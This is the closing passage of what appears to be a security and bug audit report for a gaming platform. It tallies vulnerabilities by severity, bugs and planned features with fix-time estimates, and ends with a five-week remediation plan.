  isCancelled: Boolean
}
```

---

## SUMMARY TABLE

### Security Fixes Required
```
Total Vulnerabilities: 10
Critical: 3 (SQL Injection, XSS, Auth Bypass)
High: 4 (CSRF, Rate Limiting Bypass, Privilege Escalation, IDOR)
Medium: 3 (Insecure Endpoints, Logic Flaws, DoS)

Est. Fix Time: 40 hours
Priority: URGENT
```

### Bug Fixes Required
```
Total Bugs: 15
Critical: 5
High: 5
Medium: 5

Est. Fix Time: 30 hours
Priority: HIGH
```

### Gaming Features to Add
```
Total Features: 12
Estimated Dev Time: 200 hours
Priority: MEDIUM (revenue-generating features)
```

---

## NEXT STEPS

1. **Week 1:** Fix all security vulnerabilities
2. **Week 2:** Fix critical bugs
3. **Week 3:** Implement ELO system & anti-cheat
4. **Week 4:** Add tournament improvements
5. **Week 5:** Launch beta testing
